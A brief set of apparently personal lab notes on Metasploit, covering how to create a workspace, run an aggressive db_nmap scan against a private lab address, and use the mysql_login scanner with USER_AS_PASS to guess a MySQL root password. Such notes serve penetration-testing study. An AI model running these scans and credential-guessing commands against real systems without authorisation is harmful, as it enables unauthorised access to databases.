workspace -a (insert workspace name here) to create a new workspace. 
db_nmap -A 192.168.124.129, followed by the hosts command to check the scan is saved.

When exploiting a server using Metasploit, first use the command... use auxiliary/scanner/mysql/mysql_login, followed by set RHOSTS 192.168.124.129, set USER_AS_PASS true. This will guess the password as correct since root is both the username and password. 





